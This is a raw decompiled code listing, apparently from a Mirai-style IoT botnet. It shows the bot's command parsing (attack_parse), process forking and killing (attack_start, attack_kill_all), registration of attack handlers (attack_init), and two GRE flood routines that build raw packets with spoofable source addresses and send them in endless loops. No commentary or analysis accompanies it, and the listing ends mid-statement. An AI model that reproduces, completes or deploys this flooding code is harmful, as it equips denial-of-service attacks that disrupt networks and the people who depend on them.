  if (iVar4 != -1) {
    uVar10 = table_retrieve_val(0x32,0);
    iVar4 = util_stristr(__s,sVar15,uVar10);
    if (__s[iVar4] == 0x20) {
      iVar4 = iVar4 + 1;
    }
    pbVar20 = __s + iVar4;
    iVar5 = util_memsearch(pbVar20,sVar15 - iVar4,DAT_00009030,2);
    if (iVar5 != -1) {
      if (1 < iVar5) {
        iVar5 = iVar5 + -2;
      }
      abStack_514e[iVar4 + iVar5 + 1] = 0;
      local_2c = 0;
      uVar11 = (uint)__s[iVar4];
      pbVar19 = pbVar20;
      if (uVar11 - 0x30 < 10) {
        iVar4 = 1;
        do {
          local_2c = iVar4;
          uVar11 = (uint)pbVar20[local_2c];
          pbVar19 = pbVar20 + local_2c;
          iVar4 = local_2c + 1;
        } while (uVar11 - 0x30 < 10);
      }
      if (uVar11 != 0) {
        *pbVar19 = 0;
        iVar6 = local_2c + 1;
        iVar4 = iVar6;
        if (pbVar20[iVar6] == 0x20) {
          iVar4 = local_2c + 2;
        }
        local_2c = iVar6;
        if (pbVar20[iVar6] == 0x20) {
          local_2c = iVar4;
        }
        uVar10 = util_strlen(pbVar20 + iVar4);
        iVar4 = util_stristr(pbVar20 + iVar4,uVar10,DAT_00009034);
        if (iVar4 != -1) {
          pbVar19 = pbVar20 + local_2c;
          uVar10 = util_strlen(pbVar19);
          iVar4 = util_stristr(pbVar19,uVar10,DAT_00009034);
          local_2c = local_2c + iVar4;
        }
        if (pbVar20[local_2c] == 0x22) {
          local_2c = local_2c + 1;
          pbVar19 = pbVar20 + local_2c;
          iVar4 = util_strlen(pbVar19);
          if (pbVar19[iVar4 + -1] == 0x22) {
            pbVar19 = pbVar20 + local_2c;
            iVar4 = util_strlen(pbVar19);
            pbVar19[iVar4 + -1] = 0;
          }
        }
        iVar4 = util_atoi(pbVar20,10);
        if (iVar4 - 1U < 9) {
          while (uVar11 = time((time_t *)0x0), uVar11 < (uint)(iVar4 + tVar12)) {
            sleep(1);
          }
        }
        iVar4 = local_2c;
        pbVar19 = pbVar20 + local_2c;
        uVar10 = util_strlen(pbVar19);
        iVar6 = util_stristr(pbVar19,uVar10,DAT_00009038);
        if (iVar6 == 4) {
          local_2c = 7;
          if (pbVar19[4] == 0x73) {
            local_2c = 8;
          }
          memmove(pbVar19,pbVar19 + local_2c,(1 - local_2c) + iVar5);
          local_2c = 0;
          bVar2 = pbVar20[iVar4];
          pbVar20 = pbVar19;
          while (bVar2 != 0) {
            if (bVar2 == 0x2f) {
              *pbVar20 = 0;
              break;
            }
            local_2c = local_2c + 1;
            pbVar20 = pbVar19 + local_2c;
            bVar2 = pbVar19[local_2c];
          }
          iVar4 = util_strlen(pbVar19);
          if ((0 < iVar4) && (iVar4 = util_strlen(pbVar19), iVar4 < 0x80)) {
            util_strcpy((int)local_517c + -0x297,pbVar19);
          }
          iVar4 = util_strlen(pbVar19 + local_2c + 1);
          if (iVar4 < 0x100) {
            util_zero((int)local_517c + -0x397,0xff);
            iVar4 = util_strlen(pbVar19 + local_2c + 1);
            if (0 < iVar4) {
              util_strcpy((int)local_517c + -0x397,pbVar19 + local_2c + 1);
            }
          }
        }
        else if ((pbVar20[iVar4] == 0x2f) &&
                (iVar4 = util_strlen(pbVar19 + local_2c + 1), iVar4 < 0x100)) {
          util_zero((int)local_517c + -0x397,0xff);
          iVar4 = util_strlen(pbVar19 + local_2c + 1);
          if (0 < iVar4) {
            util_strcpy((int)local_517c + -0x397,pbVar19 + local_2c + 1);
          }
        }
        memcpy((int)local_517c + -0x15,DAT_00009044,4);
        *(undefined1 *)(local_517c + -0x16a) = 10;
        goto LAB_00008814;
      }
    }
  }
  sVar22 = util_memsearch(__s,sVar15,DAT_0000903c,4);
  iVar4 = util_strcmp((int)local_517c + -0x15,DAT_00009040);
  if ((iVar4 == 0) && (iVar4 = util_strcmp((int)local_517c + -0x15,DAT_00009044), iVar4 == 0)) {
    if ((int)sVar22 < sVar15) {
      *(undefined1 *)(local_517c + -0x16a) = 10;
    }
    else {
      *(undefined1 *)(local_517c + -0x16a) = 1;
    }
  }
  else {
    *(undefined1 *)(local_517c + -0x16a) = 7;
  }
  recv(local_517c[-0x16b],__s,sVar22,0x4000);
LAB_00008814:
  local_5154 = local_5154 + 1;
  local_517c = local_517c + 0x311;
  if (local_5154 == __nmemb) goto LAB_00008554;
  goto LAB_00008834;
}

// ---- attack_get_opt_str @ 0000a140 ----

undefined4 attack_get_opt_str(int param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  int iVar2;
  
  if (param_1 != 0) {
    if (*(byte *)(param_2 + 1) != param_3) {
      iVar2 = 0;
      puVar1 = param_2 + 2;
      do {
        param_2 = puVar1;
        iVar2 = iVar2 + 1;
        if (param_1 == iVar2) {
          return param_4;
        }
        puVar1 = param_2 + 2;
      } while (*(byte *)(param_2 + 1) != param_3);
    }
    param_4 = *param_2;
  }
  return param_4;
}

// ---- attack_start @ 0000a19c ----

void attack_start(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined1 param_5
                 ,undefined4 param_6)

{
  __pid_t _Var1;
  uint uVar2;
  undefined4 *puVar3;
  
  _Var1 = fork();
  if (0 < _Var1 || _Var1 == -1) {
    return;
  }
  _Var1 = fork();
  if (_Var1 == -1) {
    exit(0);
  }
  if (_Var1 == 0) {
    sleep(param_1);
    _Var1 = getppid();
    kill(_Var1,9);
    exit(0);
  }
  if (*DAT_0000a290 != 0) {
    puVar3 = *(undefined4 **)*DAT_0000a294;
    if (*(byte *)(puVar3 + 1) != param_2) {
      uVar2 = 0;
      do {
        uVar2 = uVar2 + 1;
        if (uVar2 == *DAT_0000a290) goto LAB_0000a268;
        puVar3 = (undefined4 *)((int *)*DAT_0000a294)[uVar2];
      } while (*(byte *)(puVar3 + 1) != param_2);
    }
    (*(code *)*puVar3)(param_3,param_4,param_5,param_6);
  }
LAB_0000a268:
  exit(0);
}

// ---- attack_kill_all @ 0000a298 ----

void attack_kill_all(void)

{
  __pid_t *p_Var1;
  int iVar2;
  
  p_Var1 = DAT_0000a324;
  if (*DAT_0000a324 == 0) {
    iVar2 = DAT_0000a324[1];
    *DAT_0000a324 = 0;
  }
  else {
    kill(*DAT_0000a324,9);
    iVar2 = p_Var1[1];
    *p_Var1 = 0;
  }
  if (iVar2 == 0) {
    iVar2 = p_Var1[2];
    p_Var1[1] = 0;
  }
  else {
    kill(iVar2,9);
    iVar2 = p_Var1[2];
    p_Var1[1] = 0;
  }
  if (iVar2 != 0) {
    kill(iVar2,9);
  }
  p_Var1[2] = 0;
  return;
}

// ---- attack_parse @ 0000a328 ----

void attack_parse(uint *param_1,uint param_2)

{
  int iVar1;
  uint uVar2;
  undefined2 *__ptr;
  byte *pbVar3;
  void *pvVar4;
  int *piVar5;
  uint uVar6;
  undefined4 uVar7;
  int iVar8;
  undefined4 *__ptr_00;
  uint uVar9;
  uint *puVar10;
  int iVar11;
  byte *pbVar12;
  uint __nmemb;
  undefined4 *puVar13;
  undefined2 *puVar14;
  uint *local_30;
  
  if (3 < param_2) {
    uVar6 = *param_1;
    if ((((param_2 != 4) && (uVar2 = param_1[1], param_2 != 5)) &&
        (__nmemb = (uint)*(byte *)((int)param_1 + 5), __nmemb != 0)) &&
       (__ptr_00 = (undefined4 *)(param_2 - 6), (undefined4 *)(__nmemb * 5) <= __ptr_00)) {
      __ptr = (undefined2 *)calloc(__nmemb,0x18);
      iVar11 = param_2 + __nmemb * -5;
      pbVar12 = (byte *)((int)param_1 + 0xb);
      puVar14 = __ptr;
      do {
        pbVar3 = pbVar12;
        uVar7 = *(undefined4 *)(pbVar3 + -5);
        *(undefined4 *)(puVar14 + 8) = uVar7;
        __ptr_00 = (undefined4 *)((int)__ptr_00 + -5);
        *(byte *)(puVar14 + 10) = pbVar3[-1];
        *(undefined4 *)(puVar14 + 2) = uVar7;
        *puVar14 = 2;
        puVar14 = puVar14 + 0xc;
        pbVar12 = pbVar3 + 5;
      } while (__ptr_00 != (undefined4 *)(iVar11 + -6));
      if (__ptr_00 != (undefined4 *)0x0) {
        param_1 = (uint *)(uint)*pbVar3;
        if (param_1 == (uint *)0x0) {
          __ptr_00 = (undefined4 *)0x0;
LAB_0000a4d8:
          piVar5 = __GI___errno_location();
          *piVar5 = 0;
          attack_start(uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 |
                       uVar6 << 0x18,(char)uVar2,__nmemb,__ptr,param_1,__ptr_00);
        }
        else {
          __ptr_00 = (undefined4 *)calloc((size_t)param_1,8);
          if ((iVar11 != 7) && (*(byte *)(__ptr_00 + 1) = pbVar3[1], iVar11 != 8)) {
            uVar9 = (uint)pbVar3[2];
            iVar11 = iVar11 + -9;
            if ((int)uVar9 <= iVar11) {
              local_30 = (uint *)0x0;
              pbVar12 = pbVar3 + 3;
              puVar13 = __ptr_00;
              while( true ) {
                pvVar4 = calloc(uVar9 + 1,1);
                *puVar13 = pvVar4;
                local_30 = (uint *)((int)local_30 + 1);
                util_memcpy(pvVar4,pbVar12,uVar9);
                puVar13 = __ptr_00 + (int)local_30 * 2;
                if (local_30 == param_1) goto LAB_0000a4d8;
                iVar8 = iVar11 - uVar9;
                if (iVar8 == 0) break;
                *(byte *)(puVar13 + 1) = pbVar12[uVar9];
                iVar11 = iVar8 + -2;
                iVar1 = uVar9 + 2;
                if ((iVar8 == 1) ||
                   (uVar9 = (uint)pbVar12[uVar9 + 1], pbVar12 = pbVar12 + iVar1, iVar11 < (int)uVar9
                   )) break;
              }
            }
          }
        }
      }
      if (__ptr != (undefined2 *)0x0) {
        free(__ptr);
      }
      if (__ptr_00 != (undefined4 *)0x0) {
        if (param_1 != (uint *)0x0) {
          puVar10 = (uint *)0x0;
          do {
            iVar11 = (int)puVar10 * 2;
            puVar10 = (uint *)((int)puVar10 + 1);
            if ((void *)__ptr_00[iVar11] != (void *)0x0) {
              free((void *)__ptr_00[iVar11]);
            }
          } while (param_1 != puVar10);
        }
        free(__ptr_00);
      }
    }
  }
  return;
}

// ---- attack_get_opt_ip @ 0000a544 ----

in_addr_t attack_get_opt_ip(int param_1,undefined4 *param_2,uint param_3,in_addr_t param_4)

{
  undefined4 *puVar1;
  int iVar2;
  
  if (param_1 != 0) {
    if (*(byte *)(param_2 + 1) != param_3) {
      iVar2 = 0;
      puVar1 = param_2 + 2;
      do {
        param_2 = puVar1;
        iVar2 = iVar2 + 1;
        if (iVar2 == param_1) {
          return param_4;
        }
        puVar1 = param_2 + 2;
      } while (param_3 != *(byte *)(param_2 + 1));
    }
    if ((char *)*param_2 != (char *)0x0) {
      param_4 = inet_addr((char *)*param_2);
    }
  }
  return param_4;
}

// ---- attack_get_opt_int @ 0000a5b0 ----

undefined4 attack_get_opt_int(int param_1,int *param_2,uint param_3,undefined4 param_4)

{
  int *piVar1;
  int iVar2;
  
  if (param_1 != 0) {
    if (*(byte *)(param_2 + 1) != param_3) {
      iVar2 = 0;
      piVar1 = param_2 + 2;
      do {
        param_2 = piVar1;
        iVar2 = iVar2 + 1;
        if (param_1 == iVar2) {
          return param_4;
        }
        piVar1 = param_2 + 2;
      } while (param_3 != *(byte *)(param_2 + 1));
    }
    if (*param_2 != 0) {
      param_4 = util_atoi(*param_2,10);
    }
  }
  return param_4;
}

// ---- attack_init @ 0000a620 ----

undefined4 attack_init(void)

{
  byte bVar1;
  byte *pbVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  void *pvVar5;
  
  puVar4 = (undefined4 *)calloc(1,8);
  puVar3 = DAT_0000aa68;
  pbVar2 = DAT_0000aa64;
  bVar1 = *DAT_0000aa64;
  pvVar5 = (void *)*DAT_0000aa68;
  *puVar4 = DAT_0000aa6c;
  *(undefined1 *)(puVar4 + 1) = 0;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *puVar3 = pvVar5;
  *pbVar2 = bVar1 + 1;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa70;
  *(undefined1 *)(puVar4 + 1) = 1;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa74;
  *(undefined1 *)(puVar4 + 1) = 2;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa78;
  *(undefined1 *)(puVar4 + 1) = 9;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa7c;
  *(undefined1 *)(puVar4 + 1) = 0xd;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa80;
  *(undefined1 *)(puVar4 + 1) = 0xb;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa84;
  *(undefined1 *)(puVar4 + 1) = 3;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa88;
  *(undefined1 *)(puVar4 + 1) = 0xe;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa8c;
  *(undefined1 *)(puVar4 + 1) = 4;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa90;
  *(undefined1 *)(puVar4 + 1) = 5;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa94;
  *(undefined1 *)(puVar4 + 1) = 6;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa98;
  *(undefined1 *)(puVar4 + 1) = 7;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aa9c;
  *(undefined1 *)(puVar4 + 1) = 10;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  *puVar3 = pvVar5;
  puVar4 = (undefined4 *)calloc(1,8);
  bVar1 = *pbVar2;
  pvVar5 = (void *)*puVar3;
  *puVar4 = DAT_0000aaa0;
  *(undefined1 *)(puVar4 + 1) = 0xc;
  pvVar5 = realloc(pvVar5,(bVar1 + 1) * 4);
  bVar1 = *pbVar2;
  *puVar3 = pvVar5;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  *pbVar2 = bVar1 + 1;
  return 1;
}

// ---- attack_gre_eth @ 0000aaa4 ----

void attack_gre_eth(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  byte bVar4;
  byte bVar5;
  char cVar6;
  char cVar7;
  char cVar8;
  undefined2 uVar9;
  short sVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int __fd;
  int iVar17;
  void *pvVar18;
  int iVar19;
  undefined4 uVar20;
  ushort uVar21;
  ushort uVar22;
  undefined4 extraout_r3;
  byte *pbVar23;
  sockaddr *__addr;
  bool bVar24;
  int local_88;
  size_t local_84;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar4 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar5 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar6 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar7 = attack_get_opt_int(param_3,param_4,1,1);
  cVar8 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar16 = attack_get_opt_int(param_3,param_4,0x19,*DAT_0000b134);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar17 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar17 != -1) {
      uVar1 = uVar13 & 0xffff;
      uVar2 = uVar14 & 0xffff;
      local_2c[0] = 0;
      uVar3 = uVar12 & 0xffff;
      if (param_1 != 0) {
        iVar17 = iVar15 * 0x10000;
        uVar22 = (ushort)((uint)(iVar17 + 0x1c0000) >> 8) |
                 (ushort)(byte)((uint)(iVar17 + 0x1c0000) >> 0x18);
        do {
          iVar19 = local_2c[0];
          pvVar18 = calloc(0x5e6,4);
          *(void **)((int)pvVar11 + iVar19 * 4) = pvVar18;
          pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar4;
          pbVar23[8] = bVar5;
          *(ushort *)(pbVar23 + 4) = (ushort)((uVar3 << 0x18) >> 0x10) | (ushort)(byte)(uVar12 >> 8)
          ;
          pbVar23[9] = 0x2f;
          bVar24 = cVar6 != '\0';
          *(int *)(pbVar23 + 0xc) = iVar16;
          if (bVar24) {
            pbVar23[6] = 0x40;
            pbVar23[7] = 0;
          }
          *(undefined4 *)(pbVar23 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar23 + 2) =
               (ushort)((uint)((iVar17 + 0x420000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar17 + 0x420000) >> 0x18);
          pbVar23[0x16] = 0x65;
          pbVar23[0x17] = 0x58;
          pbVar23[0x25] = 0;
          pbVar23[0x24] = 8;
          pbVar23[0x26] = pbVar23[0x26] & 0x4f | 0x40;
          pbVar23[0x26] = pbVar23[0x26] & 0xf5 | 5;
          pbVar23[0x27] = bVar4;
          *(ushort *)(pbVar23 + 0x28) = uVar22;
          uVar21 = uVar22;
          if (bVar24) {
            uVar21 = 0x40;
          }
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((~uVar3 << 0x18) >> 0x10) | (ushort)(byte)(~uVar3 >> 8);
          if (bVar24) {
            *(ushort *)(pbVar23 + 0x2c) = uVar21;
          }
          pbVar23[0x2e] = bVar5;
          pbVar23[0x2f] = 0x11;
          iVar19 = rand_next();
          if (cVar8 == '\0') {
            *(uint *)(pbVar23 + 0x36) = ~(iVar19 - 0x400U);
          }
          else {
            *(undefined4 *)(pbVar23 + 0x36) = *(undefined4 *)(pbVar23 + 0x10);
          }
          *(int *)(pbVar23 + 0x32) = iVar19;
          local_2c[0] = local_2c[0] + 1;
          *(ushort *)(pbVar23 + 0x3e) =
               (ushort)((uint)((iVar17 + 0x80000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar17 + 0x80000) >> 0x18);
          *(ushort *)(pbVar23 + 0x3a) =
               (ushort)((uVar1 << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(ushort *)(pbVar23 + 0x3c) =
               (ushort)((uVar2 << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
          local_84 = iVar15 + 0x42;
          local_88 = iVar15 + 8;
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar17 = local_2c[0] * 0x18 + param_2;
          pvVar18 = *(void **)((int)pvVar11 + local_2c[0] * 4);
          if (*(byte *)(iVar17 + 0x14) < 0x20) {
            uVar13 = *(uint *)(iVar17 + 0x10);
            uVar12 = rand_next();
            uVar12 = (uVar13 >> 0x18 | (uVar13 & 0xff0000) >> 8 | (uVar13 & 0xff00) << 8 |
                     uVar13 << 0x18) + (uVar12 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
            *(uint *)((int)pvVar18 + 0x10) =
                 uVar12 >> 0x18 | (uVar12 & 0xff0000) >> 8 | (uVar12 & 0xff00) << 8 |
                 uVar12 * 0x1000000;
            if (iVar16 == -1) goto LAB_0000b078;
LAB_0000aecc:
            if (uVar3 != 0xffff) goto LAB_0000aedc;
LAB_0000b090:
            sVar10 = rand_next();
            *(short *)((int)pvVar18 + 4) = sVar10;
            *(ushort *)((int)pvVar18 + 0x2a) = ~(sVar10 - 1000U);
            if (uVar1 == 0xffff) goto LAB_0000b0b8;
LAB_0000aee8:
            if (uVar2 != 0xffff) goto LAB_0000aef4;
LAB_0000b0cc:
            uVar9 = rand_next();
            uVar20 = extraout_r3;
            if (cVar8 != '\0') {
              uVar20 = *(undefined4 *)((int)pvVar18 + 0x10);
            }
            *(undefined2 *)((int)pvVar18 + 0x3c) = uVar9;
            if (cVar8 == '\0') goto LAB_0000b0e8;
            *(undefined4 *)((int)pvVar18 + 0x36) = uVar20;
          }
          else {
            if (iVar16 != -1) goto LAB_0000aecc;
LAB_0000b078:
            uVar20 = rand_next();
            *(undefined4 *)((int)pvVar18 + 0xc) = uVar20;
            if (uVar3 == 0xffff) goto LAB_0000b090;
LAB_0000aedc:
            if (uVar1 != 0xffff) goto LAB_0000aee8;
LAB_0000b0b8:
            uVar9 = rand_next();
            *(undefined2 *)((int)pvVar18 + 0x3a) = uVar9;
            if (uVar2 == 0xffff) goto LAB_0000b0cc;
LAB_0000aef4:
            if (cVar8 == '\0') {
LAB_0000b0e8:
              uVar20 = rand_next();
              *(undefined4 *)((int)pvVar18 + 0x36) = uVar20;
            }
            else {
              *(undefined4 *)((int)pvVar18 + 0x36) = *(undefined4 *)((int)pvVar18 + 0x10);
            }
          }
          local_30 = rand_next();
          local_34 = rand_next();
          local_38 = rand_next();
          util_memcpy((int)pvVar18 + 0x18,&local_30,4);
          util_memcpy((int)pvVar18 + 0x1e,&local_34,4);
          util_memcpy((int)pvVar18 + 0x1c,&local_38,2);
          util_memcpy((int)pvVar18 + 0x22,(int)&local_38 + 2,2);
          if (cVar7 != '\0') {
            rand_str((int)pvVar18 + 0x42,iVar15);
          }
          *(undefined2 *)((int)pvVar18 + 10) = 0;
          uVar9 = checksum_generic(pvVar18,0x14);
          *(undefined2 *)((int)pvVar18 + 10) = uVar9;
          *(undefined2 *)((int)pvVar18 + 0x30) = 0;
          uVar9 = checksum_generic((int)pvVar18 + 0x26,0x14);
          *(undefined2 *)((int)pvVar18 + 0x30) = uVar9;
          *(undefined2 *)((int)pvVar18 + 0x40) = 0;
          uVar9 = checksum_tcpudp((int)pvVar18 + 0x26,(int)pvVar18 + 0x3a,
                                  *(undefined2 *)((int)pvVar18 + 0x3e),local_88);
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)pvVar18 + 0x10);
          *(undefined2 *)((int)pvVar18 + 0x40) = uVar9;
          *(undefined2 *)(local_2c[0] * 0x18 + param_2) = 2;
          __addr->sa_data[0] = '\0';
          __addr->sa_data[1] = '\0';
          sendto(__fd,pvVar18,local_84,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_gre_ip @ 0000b138 ----

void attack_gre_ip(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  byte bVar4;
  byte bVar5;
  char cVar6;
  char cVar7;
  char cVar8;
  undefined2 uVar9;
  short sVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int __fd;
  int iVar17;
  void *pvVar18;
  int iVar19;
  undefined4 uVar20;
  ushort uVar21;
  ushort uVar22;
  undefined4 extraout_r3;
  byte *pbVar23;
  sockaddr *__addr;
  bool bVar24;
  int local_7c;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar4 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar5 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar6 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar7 = attack_get_opt_int(param_3,param_4,1,1);
  cVar8 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar16 = attack_get_opt_int(param_3,param_4,0x19,*DAT_0000b750);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar17 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar17 != -1) {
      uVar1 = uVar13 & 0xffff;
      uVar2 = uVar14 & 0xffff;
      local_2c[0] = 0;
      uVar3 = uVar12 & 0xffff;
      if (param_1 != 0) {
        iVar17 = iVar15 * 0x10000;
        uVar22 = (ushort)((uint)(iVar17 + 0x1c0000) >> 8) |
                 (ushort)(byte)((uint)(iVar17 + 0x1c0000) >> 0x18);
        do {
          iVar19 = local_2c[0];
          pvVar18 = calloc(0x5e6,4);
          *(void **)((int)pvVar11 + iVar19 * 4) = pvVar18;
          pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar4;
          bVar24 = cVar6 != '\0';
          pbVar23[8] = bVar5;
          if (bVar24) {
            pbVar23[6] = 0x40;
            pbVar23[7] = 0;
          }
          pbVar23[9] = 0x2f;
          *(ushort *)(pbVar23 + 4) = (ushort)((uVar3 << 0x18) >> 0x10) | (ushort)(byte)(uVar12 >> 8)
          ;
          *(ushort *)(pbVar23 + 2) =
               (ushort)((uint)((iVar17 + 0x340000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar17 + 0x340000) >> 0x18);
          pbVar23[0x16] = 8;
          pbVar23[0x17] = 0;
          *(int *)(pbVar23 + 0xc) = iVar16;
          uVar20 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          pbVar23[0x18] = pbVar23[0x18] & 0x4f | 0x40;
          pbVar23[0x18] = pbVar23[0x18] & 0xf5 | 5;
          *(undefined4 *)(pbVar23 + 0x10) = uVar20;
          pbVar23[0x19] = bVar4;
          *(ushort *)(pbVar23 + 0x1a) = uVar22;
          *(ushort *)(pbVar23 + 0x1c) =
